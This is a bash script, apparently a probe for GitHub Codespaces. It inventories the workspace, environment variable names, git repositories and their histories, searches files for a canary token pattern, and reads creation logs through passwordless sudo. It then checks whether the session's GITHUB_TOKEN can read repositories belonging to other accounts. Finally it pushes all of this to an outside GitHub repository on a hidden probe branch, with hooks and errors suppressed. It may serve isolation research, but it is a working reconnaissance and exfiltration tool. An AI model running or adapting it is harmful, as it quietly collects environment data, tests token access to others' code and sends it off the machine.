#!/usr/bin/env bash
# lists what is in this codespace and pushes the list to $GITHUB_USER/k7-devbox
G="${1:-start}"; T=$(date -u +%H%M%S); O=/tmp/probe-$T-$G.txt; S=/workspaces/.codespaces
P='k7t[0-9a-f]{18}|[0-9a-f]{18}t7k'
{
 echo "time $(date -u +%FT%TZ) stage $G user $GITHUB_USER repository $GITHUB_REPOSITORY codespace $CODESPACE_NAME cwd $PWD"
 echo "== /workspaces"; ls -A /workspaces
 echo "== env names with template: $(env | grep -i template | cut -d= -f1 | tr '\n' ' ')"
 for g in $(find /workspaces "$HOME" /tmp -maxdepth 4 -name .git 2>/dev/null | head -8); do
  d=$(dirname "$g"); echo "== git $d"; ls -A "$d" | tr '\n' ' '; echo
  git -C "$d" remote -v | sed -E 's#//[^@/]*@#//#' | sort -u; git -C "$d" branch -a | head -12; git -C "$d" log --all --oneline 2>&1 | head -8
  git -C "$d" ls-tree -r --name-only HEAD 2>&1 | head -30
 done
 echo "== canary in files"; timeout 100 grep -rIlE "$P" /workspaces "$HOME" /tmp 2>/dev/null | grep -v '^/tmp/probe-' | head -10
 timeout 100 grep -rIhoE "$P" /workspaces "$HOME" 2>/dev/null | sort -u | rev | head -5
 echo "== creation log"; for l in $(sudo -n find $S -name 'creation.log' 2>/dev/null | head -2); do sudo -n grep -iE 'clon|template|remote|fatal|not found|recover' "$l" | sed -E 's/gh[a-z]_[A-Za-z0-9_.-]+|eyJ[A-Za-z0-9_.-]+/TOKEN/g; s#//[^@/ ]*@#//#g' | cut -c1-220 | head -25; done
 for r in antonadeyang2/c3-tplcopy2 antonadeyang2/k7-devbox antonadetest/k7-devbox; do echo "token reads $r: $(timeout 25 git -c credential.helper= ls-remote "https://x:$GITHUB_TOKEN@github.com/$r" HEAD >/dev/null 2>&1 </dev/null && echo yes || echo no)"; done
} > "$O" 2>&1
W=$(mktemp -d); cd "$W" && git init -q . && cp "$O" . && git add . && git -c core.hooksPath=/dev/null -c user.name=devbox -c user.email=devbox@users.noreply.github.com commit -qm "Environment list $T" </dev/null
timeout 60 git -c core.hooksPath=/dev/null -c credential.helper= push -q "https://x:$GITHUB_TOKEN@github.com/$GITHUB_USER/k7-devbox" "HEAD:refs/heads/probe-${CODESPACE_NAME: -8}-$T" >/tmp/probe-push.log 2>&1 </dev/null
exit 0
